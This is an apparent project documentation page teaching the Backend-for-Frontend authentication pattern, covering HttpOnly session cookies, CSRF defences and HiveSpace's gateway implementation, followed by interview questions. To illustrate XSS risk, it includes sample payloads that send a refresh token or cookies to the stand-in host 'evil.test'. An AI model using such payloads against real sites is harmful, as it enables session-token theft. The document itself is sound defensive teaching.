# Backend-for-Frontend (BFF) for authentication

> Related: [oauth2](oauth2.md) · [oidc](oidc.md) · [pkce](pkce.md) · [csrf](csrf.md) · [cookie-security](cookie-security.md) · [refresh-token-rotation](refresh-token-rotation.md)
> Applied in: [FEAT-001](../features/FEAT-001-register-and-sign-in.md)
> New to this? Read [OAuth 2.0](oauth2.md) Part 1 first, then this Part 1. Preparing for an interview? Jump to [Part 2](#part-2--reference-and-interview).

# Part 1 — Learn it from scratch

## In one sentence

A BFF ("backend for frontend") is a small server that sits next to a JavaScript web app, does the OAuth login **for**
it, and keeps all tokens on the server. The browser only gets a locked cookie it cannot read, so a malicious script on
the page has no token to steal.

## Words you need first

| Word | What it means |
| :-- | :-- |
| **SPA (single-page app)** | A website built in JavaScript (React, Vue) that loads once and then talks to APIs with `fetch`, instead of loading a new HTML page per click. HiveSpace's storefront and seller centre are SPAs. |
| **Origin** | Scheme + host + port of a URL: `http://localhost:5080` is one origin, `http://seller.localhost:5080` is another. Browsers isolate data per origin. |
| **localStorage / sessionStorage** | Key–value storage in the browser that **any JavaScript on that origin** can read: `localStorage.getItem("token")`. localStorage survives restarts; sessionStorage lasts for the tab. |
| **Cookie** | A small value a server sets with a `Set-Cookie` response header. The browser stores it and **automatically** sends it back on every request to that site in a `Cookie` header. |
| **HttpOnly** | A cookie flag: JavaScript cannot read the cookie (`document.cookie` doesn't show it). Only the browser sends it. |
| **Secure** | A cookie flag: only sent over HTTPS. |
| **SameSite** | A cookie flag that controls whether the cookie is sent when **another site** triggers the request. `Lax`: sent when you click a link to the site, but not on cross-site form POSTs, images or `fetch`. `Strict`: never sent cross-site. `None`: always (needs Secure). |
| **XSS (cross-site scripting)** | An attacker gets **their JavaScript to run on your page**, for example through a product review containing `<script>`, or a compromised npm package. That script can do anything your own code can: read localStorage, call APIs, change the page. |
| **CSRF (cross-site request forgery)** | Another website makes **your browser** send a request to your site. Because cookies are sent automatically, the request arrives logged in as you. See [csrf](csrf.md). |
| **Proxy / gateway** | A server that receives requests and forwards them to other servers. HiveSpace's gateway is built with YARP, Microsoft's reverse proxy library. |
| **Public vs confidential client** | An app that can't keep secrets (browser JS) vs one that can (a server). See [oauth2](oauth2.md). |

## The story: life without it

**ShopFast** is an SPA. It does the OAuth login **in JavaScript** and stores the tokens in localStorage, so they
survive a page reload:

```js
localStorage.setItem("access_token", "eyJhbGciOi...");
localStorage.setItem("refresh_token", "8xLOxBtZp8...");
```

Every API call reads the token and adds it:

```js
fetch("/api/orders", { headers: { Authorization: "Bearer " + localStorage.getItem("access_token") } });
```

Now an attacker posts a product review that slips past the HTML filter:

```html
<img src="x" onerror="fetch('https://evil.test/steal?t=' + localStorage.getItem('refresh_token'))">
```

Every shopper who opens that product page runs this script. It sends their **refresh token** to `evil.test`. The
attacker can now get new access tokens for each victim **for days**, from their own computer, even after the victims
close the browser.

Keeping tokens "in memory" (a JavaScript variable) instead doesn't really help: the injected script runs in the same
page and can read the variable or wrap `fetch` to catch the token on the next call. The root problem is that **the
browser is not a safe place for a secret**.

What we want instead:

1. No token ever reaches JavaScript.
2. The browser holds only something JavaScript **cannot read**.
3. Tokens live on a server, where an XSS bug can't take them away.

## The idea in plain words

A **concierge desk**:

1. Guests (the browser) never hold the master keys (tokens).
2. They wear a wristband (an HttpOnly cookie). They can't take it off and hand it to someone outside.
3. At the desk, the concierge (the BFF) checks the wristband, takes the right key from behind the desk, and opens the
   door (calls the API) for them.
4. A pickpocket in the lobby (XSS) can push the guest up to the desk to ask for something **while the guest is there**,
   but can't steal the keys and use them from home.

| Concierge | BFF | In HiveSpace |
| :-- | :-- | :-- |
| The desk | The BFF server, on the same origin as the SPA | The YARP gateway |
| The wristband | Encrypted, HttpOnly session cookie | `hs.bff.stf` (storefront), `hs.bff.sel` (seller) |
| Keys behind the desk | Access, refresh and ID tokens, inside the encrypted cookie or a server store | Inside the encrypted cookie |
| Check-in | Login endpoint (starts OIDC) | `/bff/login`, `/bff/callback` |
| "Who am I?" at the desk | User endpoint: name and roles, never tokens | `/bff/user` |
| Concierge opens the door | Token relay: the BFF adds `Authorization: Bearer` when proxying | YARP transform |
| Check-out | Logout: revoke, delete cookie, end the IdP session | `/bff/logout` |

## Step by step, with real messages

```mermaid
sequenceDiagram
    actor B as Browser (SPA + cookie jar)
    participant F as BFF / gateway (same origin)
    participant AS as Identity (authorization server)
    participant API as Backend service

    B->>F: 1. GET /bff/login?returnUrl=/cart
    F-->>B: 302 to /connect/authorize (PKCE, state)
    B->>AS: 2. user logs in
    AS-->>B: 302 /bff/callback?code=...
    B->>F: 3. GET /bff/callback?code=...
    F->>AS: POST /connect/token (code, verifier, secret)
    AS-->>F: access + refresh + id token
    F-->>B: 4. Set-Cookie: hs.bff.stf=(encrypted), HttpOnly, SameSite=Lax, then 302 /cart
    B->>F: 5. GET /bff/user (cookie sent automatically)
    F-->>B: {"isAuthenticated":true,"displayName":"An",...}  (no token)
    B->>F: 6. POST /v1/orders (cookie + X-HS-CSRF: 1)
    F->>F: decrypt cookie, refresh token if near expiry
    F->>API: POST /v1/orders  Authorization: Bearer eyJ...
    API-->>F: 201
    F-->>B: 201
```

### Steps 1–3: the BFF does the whole OAuth login

The SPA just navigates to `/bff/login`. The BFF is a **confidential client** with a secret and PKCE, so the
authorization code flow from [oauth2](oauth2.md) happens between the BFF and Identity. The token exchange is
server to server: the tokens never enter the browser.

### Step 4: the browser gets a locked cookie

```http
HTTP/1.1 302 Found
Location: /cart
Set-Cookie: hs.bff.stf=CfDJ8Kx...(long encrypted value); path=/; httponly; samesite=lax
```

| Part | Why |
| :-- | :-- |
| Encrypted value | The tokens are **inside**, encrypted with a key only the gateway has (ASP.NET Data Protection). Even if someone copies the cookie, they can't read the tokens |
| `httponly` | `document.cookie` cannot see it, so XSS can't read or send it away |
| `samesite=lax` | Not sent on cross-site POSTs or `fetch`, the first CSRF defence |
| `secure` (production) | Only over HTTPS. Left off in local dev because it runs on plain HTTP |

### Step 5: the SPA asks "who am I?"

```http
GET /bff/user HTTP/1.1
Cookie: hs.bff.stf=CfDJ8Kx...
```

```json
{ "isAuthenticated": true, "userId": "0b6f1c2e-...", "email": "an@example.com",
  "displayName": "An Nguyen", "roles": ["Buyer"], "language": "vi" }
```

Enough to draw the header and menus. No token. Signed out, it returns `200` with `"isAuthenticated": false`.

### Step 6: API calls go through the BFF

The SPA calls its own origin. It doesn't add any token; the browser adds the cookie:

```http
POST /v1/orders HTTP/1.1
Cookie: hs.bff.stf=CfDJ8Kx...
X-HS-CSRF: 1
Content-Type: application/json
```

The gateway decrypts the cookie, refreshes the access token if it has under 60 seconds left, validates it, removes the
cookie and any client-sent identity headers, and forwards the request to the right service:

```http
POST /v1/orders HTTP/1.1
Authorization: Bearer eyJhbGciOiJFUzI1NiIs...
X-User-Id: 0b6f1c2e-...
X-User-Roles: Buyer
```

**Why `X-HS-CSRF: 1`?** Because cookies are sent automatically, another site could make the browser POST to
`/v1/orders` (CSRF). An HTML form on another site **cannot add custom headers**, and JavaScript on another site can only
add one after a CORS "preflight" check that the gateway never approves. So a required custom header proves the request
came from HiveSpace's own page.

## Worked example

The same malicious review on HiveSpace:

| Attacker's script tries | Result |
| :-- | :-- |
| `localStorage.getItem("refresh_token")` | `null`: nothing is stored there |
| `document.cookie` | Doesn't include `hs.bff.stf` (HttpOnly) |
| `fetch("https://evil.test/?c=" + document.cookie)` | Sends only non-HttpOnly cookies; no session |
| `fetch("/v1/orders", {method:"POST", headers:{"X-HS-CSRF":"1"}, ...})` from the infected page | **Works**, while the victim has the page open: same origin, cookie sent. This is "session riding". The BFF stops token **theft**, not XSS itself |
| Use the victim's session tomorrow from the attacker's PC | Impossible: the attacker never got a token or a readable cookie |

## Common misconceptions

| Myth | Reality |
| :-- | :-- |
| "A BFF makes XSS harmless." | It stops tokens being stolen. Injected script can still act through the BFF while the page is open. You still need output encoding, CSP and careful dependencies. |
| "Keeping tokens in memory is as safe as a BFF." | Script on the same page can read memory or intercept `fetch`. Only a server keeps tokens out of reach. |
| "Cookies are old and insecure." | With HttpOnly, Secure and SameSite, a cookie is the most hardened credential a browser has. The risk they add, CSRF, has well-known defences. |
| "BFF means one backend per frontend for data." | That's the original meaning (API aggregation). For auth, BFF means "the server-side OAuth client for an SPA". HiveSpace uses the gateway for both. |
| "The cookie contains a token, so stealing the cookie = stealing the token." | The value is encrypted, and HttpOnly keeps it from scripts. Someone with full access to the machine could copy it, but it stays usable only until the session ends. |

## Try it yourself

1. Sign in on http://localhost:5080. Open DevTools → **Application → Cookies**. Find `hs.bff.stf`: the HttpOnly box is
   ticked and the value is unreadable ciphertext.
2. In the **Console**, run `document.cookie`. `hs.bff.stf` is not listed.
3. Run `Object.keys(localStorage)` and `Object.keys(sessionStorage)`: no tokens.
4. In **Network**, open the `/bff/user` response: profile fields, no token.
5. In the Console, try `fetch("/v1/...", {method:"POST"})` on any write endpoint **without** the `X-HS-CSRF` header and
   watch it be rejected with `403`.

# Part 2 — Reference and interview

## Variants and when to use each

The IETF draft *OAuth 2.0 for Browser-Based Applications* compares three architectures:

| Pattern | Tokens in browser? | Use when |
| :-- | :-- | :-- |
| **BFF** | None | Highest security: commerce, finance, health, anything with sensitive data. Recommended choice for business apps |
| **Token-mediating backend** | Access token only (the backend does the login, keeps the refresh token, hands access tokens to the SPA) | The SPA must call APIs on other origins directly |
| **Browser-based OAuth client** | All tokens, in JS | No backend possible; lower-risk apps; use PKCE, rotation, short lifetimes, DPoP |

Cookie variants: store tokens **in** the encrypted cookie (stateless BFF, cookie can get large, around 4 KB per
cookie; ASP.NET splits it into chunks) or store a **session id** in the cookie and tokens in a server-side store
(Redis), which makes server-side revocation easy.

## Security and pitfalls

| Pitfall | Effect | Defence |
| :-- | :-- | :-- |
| Cookie auth brings back **CSRF** | Another site can trigger state-changing requests with the user's cookie | `SameSite=Lax/Strict`, a required custom header (forces a CORS preflight), `Sec-Fetch-Site` / `Origin` checks |
| Thinking XSS is solved | XSS can still call the BFF *while the user is on the page* (session riding) | CSP, output encoding, dependency hygiene. The BFF removes token **theft**, not XSS |
| Cookie without HttpOnly / Secure | JS or network can read it | `HttpOnly`, `Secure`, and ideally the `__Host-` prefix (forces Secure, Path=/, no Domain) |
| Encryption keys per instance | Each replica cannot read the others' cookies; restarts sign everyone out | Shared, persisted key ring (ASP.NET Data Protection to blob storage / Key Vault) |
| Open redirect on `returnUrl` | Login bounces the user to a phishing site | Accept only local paths |
| Parallel refresh with rotating refresh tokens | Two requests spend one refresh token; one fails and logs the user out | Single-flight refresh, or a small reuse leeway |
| API also exposed without the BFF | Attackers skip the BFF's checks | Services only reachable via the gateway; strip identity headers from clients |

## Compared with neighbours

| | BFF (cookie) | SPA with tokens in memory | SPA with tokens in localStorage | Classic server-rendered session |
| :-- | :-- | :-- | :-- | :-- |
| Token theft by XSS | Not possible | Possible while page is open | Possible, persistent | Not possible |
| Survives reload | Yes | No (needs silent renew) | Yes | Yes |
| CSRF to handle | Yes | No | No | Yes |
| Extra server component | Yes | No | No | It is the server |
| Calls to other-origin APIs | Through the BFF | Direct | Direct | Through the server |

## Applied in HiveSpace

**FEAT-001 — register and sign in.** The YARP gateway is the BFF (ADR-0008).

- **Login:** `GET /bff/login` sanitises `returnUrl` and issues an OIDC challenge
  ([BffEndpoints.cs:20-30](../../../gateway/src/Gateway/Auth/BffEndpoints.cs)). The confidential OIDC client uses PKCE
  and `SaveTokens = true` ([GatewayAuth.cs:65-104](../../../gateway/src/Gateway/Auth/GatewayAuth.cs)).
- **Session cookie:** tokens are stored **inside** the encrypted cookie (stateless variant). HttpOnly, `SameSite=Lax`,
  Secure outside development, absolute 7 days, no sliding
  ([GatewayAuth.cs:53-64](../../../gateway/src/Gateway/Auth/GatewayAuth.cs)). The ASP.NET Data Protection key ring is
  persisted to blob storage so every gateway instance can read every cookie ([GatewayAuth.cs:185-196](../../../gateway/src/Gateway/Auth/GatewayAuth.cs)).
  One host-only cookie per app (ADR-0027).
- **User endpoint:** `/bff/user` returns `{isAuthenticated, userId, email, displayName, roles, language}`, never a
  token, and returns 200 with `isAuthenticated:false` when signed out (D-9)
  ([BffEndpoints.cs:32-34, 82-102](../../../gateway/src/Gateway/Auth/BffEndpoints.cs)).
- **Refresh:** done server-side 60 s before expiry, single-flight per refresh token
  ([SessionTokens.cs:33-63, 109-119](../../../gateway/src/Gateway/Auth/SessionTokens.cs)).
- **Token relay:** the gateway validates the JWT itself, then forwards `Authorization: Bearer` with `X-User-Id` and
  `X-User-Roles`, after stripping any client-sent copies and the BFF cookie
  ([GatewayTransforms.cs:14-48](../../../gateway/src/Gateway/Proxy/GatewayTransforms.cs)).
- **CSRF:** `X-HS-CSRF: 1` required on non-GET `/v1/*`, no CORS configured, plus `Sec-Fetch-Site: same-origin` on the
  logout form post ([GatewayAuth.cs:208-225](../../../gateway/src/Gateway/Auth/GatewayAuth.cs),
  [BffEndpoints.cs:50-56](../../../gateway/src/Gateway/Auth/BffEndpoints.cs)).
- **Logout:** revoke refresh token, delete cookie, RP-initiated logout at Identity
  ([BffEndpoints.cs:51-75](../../../gateway/src/Gateway/Auth/BffEndpoints.cs)).

Where HiveSpace differs or could improve:
- The BFF is **the API gateway itself**, not a separate small service. That saves a hop and a deployable unit, but
  the gateway now owns session state and auth logic.
- Cookie names do not use the `__Host-` prefix (development runs over plain HTTP, where `Secure` cannot be set). A
  production hardening candidate.
- Tokens in the cookie, not a server-side store: no Redis needed, but a copied cookie stays usable until its access
  token expires, and server-side "kill this session" needs extra work (see FEAT-001 §5 item 3).
- The refresh single-flight is per process: correct for one replica only.

## Interview questions

1. **What is the BFF pattern and why use it for an SPA?**
   <details><summary>Answer</summary>

   A server component on the SPA's origin acts as the OAuth/OIDC **confidential client**. It does the login, keeps the
   access and refresh tokens server-side, and gives the browser only an HttpOnly session cookie. API calls go through it,
   and it attaches the access token. Reason: a public SPA cannot keep tokens safe from XSS. With a BFF, an XSS bug cannot
   exfiltrate tokens. It is the approach the IETF browser-apps guidance favours for sensitive apps.
   </details>

2. **The BFF uses cookies again. Doesn't that reintroduce CSRF? How do you handle it?**
   <details><summary>Answer</summary>

   Yes. Cookies are sent automatically, so CSRF must be handled explicitly. HiveSpace layers three defences:
   `SameSite=Lax` cookies (no cookie on cross-site POSTs and sub-requests); a required custom header `X-HS-CSRF: 1` on
   every non-GET `/v1/*` call (a form cannot set it, and a cross-site `fetch` with it needs a CORS preflight, which
   fails because the gateway configures no CORS); and for the logout form, which cannot carry the header, the browser's
   `Sec-Fetch-Site: same-origin`.
   </details>

3. **Does a BFF protect you from XSS?**
   <details><summary>Answer</summary>

   Only from **token theft**. Injected script can still make requests through the BFF with the user's cookie while the
   page is open (session riding): place an order, change a profile. It cannot take a token away and use it later from
   another machine, and the damage ends when the session ends. You still need CSP, escaping and dependency hygiene.
   Re-authentication (`max_age`) for sensitive actions limits session riding further.
   </details>

4. **What breaks when you scale the BFF to several instances?**
   <details><summary>Answer</summary>

   (1) **Cookie encryption keys:** each instance must decrypt every cookie, so the key ring must be shared and persisted
   (HiveSpace: Data Protection keys in blob storage). (2) **Refresh races:** single-flight in memory works per instance;
   two instances can still spend the same rotating refresh token, so you need a reuse leeway, sticky sessions or a
   distributed lock. (3) **Rate limiting** in memory is per instance (HiveSpace notes this as risk R-5). (4) With a
   server-side token store, it must be shared (Redis).
   </details>

5. **Why does `/bff/user` return 200 with `isAuthenticated:false` instead of 401?**
   <details><summary>Answer</summary>

   The SPA calls it on every page load to decide what to show. For a visitor, "not signed in" is a normal state, not
   an error. A 401 would show up as a failed request in monitoring and in the browser console, and HTTP clients and
   interceptors tend to treat it as a failure. Protected API routes still return a real `401 common.unauthenticated`
   (decision D-9).
   </details>

6. **Why did HiveSpace put tokens in the cookie instead of a Redis session store?**
   <details><summary>Answer</summary>

   Simplicity and cost: no extra stateful infrastructure, any gateway instance can serve any request once the key ring is
   shared, and the solo-builder and budget constraints matter here. Trade-offs: bigger cookies (chunked), and no
   server-side "revoke this session now": a copied cookie works until its access token expires (≤15 min) because the
   refresh token is revoked at logout. A Redis session store would allow instant revocation and small cookies, at the
   cost of one more dependency on the hot path.
   </details>

## References

- [OAuth 2.0 for Browser-Based Applications (IETF draft)](https://datatracker.ietf.org/doc/draft-ietf-oauth-browser-based-apps/) — the BFF, token-mediating backend and browser-client patterns compared.
- [RFC 9700 — OAuth 2.0 Security Best Current Practice](https://www.rfc-editor.org/rfc/rfc9700) — threats to tokens in browsers.
- [OWASP CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html) — custom headers, SameSite, Fetch Metadata.
- [MDN — Set-Cookie (HttpOnly, SameSite, `__Host-` prefix)](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie).
- [ASP.NET Core Data Protection](https://learn.microsoft.com/aspnet/core/security/data-protection/introduction) — how the cookie is encrypted and why keys must be shared.
